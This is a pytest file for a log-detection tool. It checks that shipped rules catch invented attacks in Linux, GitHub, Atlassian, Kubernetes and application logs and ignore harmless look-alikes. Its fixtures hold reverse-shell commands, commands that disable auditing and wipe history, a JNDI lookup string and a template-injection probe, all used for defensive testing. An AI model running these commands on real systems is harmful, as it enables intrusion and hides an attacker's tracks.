"""Shipped rules for Linux, GitHub, Atlassian, OpenCanary, Kubernetes and application logs.

Each rule fires on an invented attack event and stays quiet on a look-alike that a busy
system writes every day. Every value in this module is invented.
"""

from __future__ import annotations

import json
from collections import Counter
from datetime import UTC, datetime, timedelta
from pathlib import Path

import pytest

from tracewright.detect.run import StoredAlert, packaged_rules_dir, run_detections
from tracewright.ingest.run import ingest_paths
from tracewright.store import CaseStore

T0 = datetime(2026, 12, 6, 18, 46, 0, tzinfo=UTC)
SECRET = "Synth" + "Value9x"


def _lines(path: Path, rows: list[dict]) -> None:
    path.write_text("".join(json.dumps(row) + "\n" for row in rows), encoding="utf-8")


def _canary(minute: int, logtype: int, port: int) -> dict:
    stamp = (T0 + timedelta(minutes=minute)).strftime("%Y-%m-%d %H:%M:%S.%f")
    return {
        "dst_host": "192.0.2.10",
        "dst_port": port,
        "local_time": stamp,
        "local_time_adjusted": stamp,
        "logdata": {"USERNAME": "admin", "PASSWORD": SECRET} if logtype in (3001, 4002) else {},
        "logtype": logtype,
        "node_id": "canary-1",
        "src_host": "203.0.113.61",
        "src_port": 51234,
        "utc_time": stamp,
    }


def _github(minute: int, actor: str, action: str, **fields: object) -> dict:
    millis = int((T0 + timedelta(minutes=minute)).timestamp() * 1000)
    return {
        "@timestamp": millis,
        "_document_id": f"corp-doc-{minute:04d}",
        "action": action,
        "actor": actor,
        "actor_ip": "203.0.113.40",
        "created_at": millis,
        "org": "corp-example",
        **fields,
    }


def _atlassian(minute: int, user: str, category: str, action: str) -> dict:
    return {
        "affectedObjects": [{"id": "1", "name": "WEB", "type": "PROJECT", "uri": "/projects/WEB"}],
        "auditType": {"action": action, "area": "SECURITY", "category": category, "level": "BASE"},
        "author": {"id": "2", "name": user, "type": "user", "uri": f"/users/{user}"},
        "changedValues": [],
        "extraAttributes": [],
        "method": "Browser",
        "source": "203.0.113.50",
        "system": "https://git.corp.example",
        "timestamp": {"epochSecond": int((T0 + timedelta(minutes=minute)).timestamp()), "nano": 0},
        "version": "1.0",
    }


def _k8s(minute: int, user: str, verb: str, ref: dict, code: int = 200, **fields: object) -> dict:
    stamp = (T0 + timedelta(minutes=minute)).strftime("%Y-%m-%dT%H:%M:%S.000000Z")
    return {
        "kind": "Event",
        "apiVersion": "audit.k8s.io/v1",
        "level": "RequestResponse",
        "auditID": f"0b3f8e2a-0000-4000-8000-{minute:012d}",
        "stage": "ResponseComplete",
        "requestURI": fields.pop("uri", f"/api/v1/{ref.get('resource', '')}"),
        "verb": verb,
        "user": {"username": user, "groups": ["system:authenticated"]},
        "sourceIPs": ["203.0.113.30"],
        "userAgent": "kubectl/v1.29.0",
        "objectRef": {"apiVersion": "v1", **ref},
        "responseStatus": {"metadata": {}, "code": code},
        "requestReceivedTimestamp": stamp,
        "stageTimestamp": stamp,
        **fields,
    }


def _pod(volumes: list[dict], security: dict | None = None) -> dict:
    container: dict[str, object] = {"name": "web", "image": "registry.corp.example/web:1.0"}
    if security is not None:
        container["securityContext"] = security
    return {"kind": "Pod", "apiVersion": "v1", "spec": {"containers": [container], "volumes": volumes}}


def _hex(text: str) -> str:
    return text.encode("utf-8").hex().upper()


def _execve(serial: int, *args: str) -> str:
    # auditd writes an argument with a space or a quote as hex, and any other as quoted text.
    parts = []
    for index, arg in enumerate(args):
        value = _hex(arg) if any(ch in arg for ch in " \"'") else f'"{arg}"'
        parts.append(f"a{index}={value}")
    return f"type=EXECVE msg=audit(1796670000.{serial:03d}:{serial}): argc={len(args)} " + " ".join(parts)


AUDIT = [
    # Attacks.
    _execve(101, "auditctl", "-D"),
    _execve(102, "/sbin/auditctl", "-e", "0"),
    _execve(103, "systemctl", "stop", "auditd"),
    _execve(104, "setenforce", "0"),
    _execve(105, "bash", "-c", "bash -i >& /dev/tcp/203.0.113.9/4444 0>&1"),
    _execve(106, "nc", "203.0.113.9", "4444", "-e", "/bin/sh"),
    _execve(107, "rm", "-f", "/root/.bash_history"),
    _execve(108, "/usr/bin/shred", "-u", "/home/app/.zsh_history"),
    # Look-alikes: listing audit rules, checking the daemon, a port check, rsync and sed.
    _execve(201, "auditctl", "-l"),
    _execve(202, "systemctl", "status", "auditd"),
    _execve(203, "getenforce"),
    _execve(204, "bash", "-c", "echo > /dev/tcp/192.0.2.20/443"),
    _execve(205, "rsync", "-e", "ssh", "/srv/data", "backup.corp.example:/srv"),
    _execve(206, "sed", "-e", "s/a/b/", "/etc/hosts"),
    _execve(207, "rm", "-f", "/tmp/build.log"),
]


def _sysmon(second: int, image: str, command: str) -> str:
    return (
        "<Event><System><Provider Name='Linux-Sysmon'/><EventID>1</EventID>"
        f"<TimeCreated SystemTime='2026-12-06T18:51:{second:02d}.000Z'/>"
        "<Channel>Linux-Sysmon/Operational</Channel><Computer>lnx01</Computer></System><EventData>"
        f"<Data Name='Image'>{image}</Data><Data Name='CommandLine'>{command}</Data>"
        "<Data Name='User'>app</Data></EventData></Event>"
    )


SYSMON = (
    "<Events>"
    + _sysmon(0, "/bin/bash", "bash -c bash -i &gt;&amp; /dev/tcp/203.0.113.9/4444 0&gt;&amp;1")
    + _sysmon(1, "/usr/bin/ncat", "ncat 203.0.113.9 4444 -e /bin/sh")
    # Look-alikes: a port check, rsync over ssh and sed.
    + _sysmon(2, "/bin/bash", "bash -c echo &gt; /dev/tcp/192.0.2.20/443")
    + _sysmon(3, "/usr/bin/rsync", "rsync -e ssh /srv/data backup.corp.example:/srv")
    + _sysmon(4, "/usr/bin/sed", "sed -e s/a/b/ /etc/hosts")
    + "</Events>"
)

SYSLOG = [
    "Dec  6 18:46:00 web1 usermod[3301]: add 'svc-backup' to group 'sudo'",
    "Dec  6 18:46:05 web1 sshd[2204]: Accepted password for root from 203.0.113.9 port 50300 ssh2",
    # Look-alikes: a group that grants nothing, and a sign-in by an ordinary account.
    "Dec  6 18:46:10 web1 usermod[3302]: add 'jordan' to group 'docker-readers'",
    "Dec  6 18:46:15 web1 sshd[2205]: Accepted publickey for jordan from 198.51.100.4 port 4022 ssh2: ED25519 SHA256:x",
]

JAVA = """\
2026-12-06 18:47:00,001 [exec-1] WARN Api - Bad header: ${jndi:ldap://203.0.113.9:1389/a}
2026-12-06 18:47:02,001 [http-nio-8080-exec-2] ERROR com.example.Api - Payload rejected
java.io.InvalidClassException: org.apache.commons.collections.functors.InvokerTransformer
\tat java.io.ObjectInputStream.readObject(ObjectInputStream.java:431)
2026-12-06 18:47:05,001 [http-nio-8080-exec-3] ERROR com.example.Api - Request failed
java.lang.NullPointerException: order was null
\tat com.example.Api.handle(Api.java:52)
"""

SPRING = """\
2026-12-06 18:48:00.123 ERROR 4211 --- [nio-8080-exec-1] o.s.w.s.Servlet : Bad field class.module.classLoader
org.springframework.beans.InvalidPropertyException: Invalid property
\tat org.springframework.beans.BeanWrapperImpl.getPropertyValue(BeanWrapperImpl.java:707)
"""

PYTHON = """\
2026-12-06 18:49:00,100 ERROR app.views: Template failed for {{ ''.__class__.__mro__[1].__subclasses__() }}
Traceback (most recent call last):
  File "/srv/app/views.py", line 41, in render
    raise TemplateError(msg)
jinja2.exceptions.TemplateError: bad template
2026-12-06 18:49:05,100 ERROR app.views: Order lookup failed
Traceback (most recent call last):
  File "/srv/app/views.py", line 60, in order
    raise KeyError(key)
KeyError: 'order-17'
"""

SQL = """\
2026-12-06 18:50:00,000 ERROR db: You have an error in your SQL syntax; check the manual near ''' at line 1
2026-12-06 18:50:01,000 ERROR db: sqlite3.OperationalError: unrecognized token: "'"
2026-12-06 18:50:02,000 ERROR db: Deadlock found when trying to get lock; try restarting transaction
"""


@pytest.fixture(scope="module")
def detected(tmp_path_factory: pytest.TempPathFactory) -> list[StoredAlert]:
    root = tmp_path_factory.mktemp("shipped")
    logs = root / "logs"
    logs.mkdir()
    _lines(
        logs / "opencanary.log",
        [
            _canary(0, 4002, 22),
            _canary(1, 3001, 80),
            _canary(2, 5001, 445),
            _canary(3, 1001, 0),
        ],
    )
    _lines(
        logs / "github-audit-stream.json",
        [
            _github(0, "alex", "repo.access", repo="corp-example/web", visibility="public"),
            _github(1, "blair", "repo.transfer_outgoing", repo="corp-example/tools"),
            _github(2, "casey", "protected_branch.destroy", repo="corp-example/web"),
            _github(3, "dee", "org.disable_two_factor_requirement"),
            _github(4, "erin", "business.add_admin", user="new-owner"),
            # Look-alikes: a repository made private, a branch rule changed, and a push.
            _github(5, "finn", "repo.access", repo="corp-example/docs", visibility="private"),
            _github(6, "gale", "protected_branch.update_require_code_owner_review", repo="corp-example/web"),
            _github(7, "hale", "git.push", repo="corp-example/web"),
        ],
    )
    _lines(
        logs / "20261206-00000.audit.log",
        [
            _atlassian(0, "alex", "Permissions", "Global permission granted"),
            _atlassian(1, "blair", "Data pipeline", "Full data export triggered"),
            _atlassian(2, "casey", "Projects", "Project secret scanning rule deleted"),
            _atlassian(3, "dee", "Repositories", "Repository secret scanning rule deleted"),
            # Look-alikes: a project permission and a new secret scanning rule.
            _atlassian(4, "erin", "Permissions", "Project permission granted"),
            _atlassian(5, "finn", "Projects", "Project secret scanning rule created"),
        ],
    )
    pods = {"resource": "pods", "namespace": "default"}
    _lines(
        logs / "kube-apiserver-audit.log",
        [
            _k8s(
                0,
                "alex@corp.example",
                "create",
                {"resource": "pods", "namespace": "prod", "name": "web-1", "subresource": "exec"},
                101,
                uri="/api/v1/namespaces/prod/pods/web-1/exec?command=%2Fbin%2Fsh&container=web&stdin=true",
            ),
            _k8s(
                1,
                "blair@corp.example",
                "create",
                pods,
                201,
                requestObject=_pod([{"name": "h", "hostPath": {"path": "/"}}]),
            ),
            _k8s(
                2,
                "casey@corp.example",
                "create",
                pods,
                201,
                requestObject=_pod([], {"capabilities": {"add": ["SYS_ADMIN"]}}),
            ),
            _k8s(3, "system:anonymous", "list", {"resource": "secrets", "namespace": "kube-system"}, 200),
            # Look-alikes: a pod with its own volume, a log read, and health checks.
            _k8s(4, "dee@corp.example", "create", pods, 201, requestObject=_pod([{"name": "d", "emptyDir": {}}])),
            _k8s(5, "erin@corp.example", "get", {"resource": "pods", "namespace": "prod", "subresource": "log"}),
            _k8s(6, "system:anonymous", "get", {}, 200, uri="/healthz"),
            _k8s(7, "system:anonymous", "get", {}, 200, uri="/version"),
            _k8s(8, "system:anonymous", "list", {"resource": "secrets", "namespace": "kube-system"}, 403),
        ],
    )
    (logs / "audit.log").write_text("\n".join(AUDIT) + "\n", encoding="utf-8")
    (logs / "events.xml").write_text(SYSMON, encoding="utf-8")
    (logs / "auth.log").write_text("\n".join(SYSLOG) + "\n", encoding="utf-8")
    (logs / "api.log").write_text(JAVA, encoding="utf-8")
    (logs / "spring.log").write_text(SPRING, encoding="utf-8")
    (logs / "django.log").write_text(PYTHON, encoding="utf-8")
    (logs / "db.log").write_text(SQL, encoding="utf-8")

    store = CaseStore(root / "case.duckdb")
    ingest_paths(store, [logs], workers=0)
    report, alerts = run_detections(store, packaged_rules_dir())
    store.close()
    assert report.rule_errors == []
    assert report.partial_rules == []
    return alerts


def _evidence(alerts: list[StoredAlert]) -> Counter[str]:
    counts: Counter[str] = Counter()
    for alert in alerts:
        if alert.analytic_id.startswith("sigma:tw-"):
            counts[alert.analytic_id.removeprefix("sigma:")] += alert.evidence_count
    return counts


EXPECTED = {
    "tw-canary-login": 2,
    "tw-canary-probe": 1,
    "tw-github-repo-public": 1,
    "tw-github-repo-transfer": 1,
    "tw-github-branch-protection": 1,
    "tw-github-security-off": 1,
    "tw-github-enterprise-owner": 1,
    "tw-atlassian-global-permission": 1,
    "tw-atlassian-data-export": 1,
    "tw-atlassian-secret-scanning": 2,
    "tw-k8s-pod-exec": 1,
    "tw-k8s-host-access": 2,
    "tw-k8s-anonymous": 1,
    "tw-linux-audit-off": 4,
    "tw-linux-reverse-shell": 2,
    "tw-linux-reverse-shell-audit": 2,
    "tw-linux-history-wiped": 2,
    "tw-linux-admin-group": 1,
    "tw-linux-root-ssh": 1,
    "tw-applog-jndi": 1,
    "tw-applog-java-gadget": 1,
    "tw-applog-spring-classloader": 1,
    "tw-applog-template-injection": 1,
    "tw-applog-sql-syntax": 2,
}


@pytest.mark.parametrize("rule_id", sorted(EXPECTED))
def test_rule_fires_on_attack_and_not_on_look_alike(detected: list[StoredAlert], rule_id: str) -> None:
    assert _evidence(detected)[rule_id] == EXPECTED[rule_id]
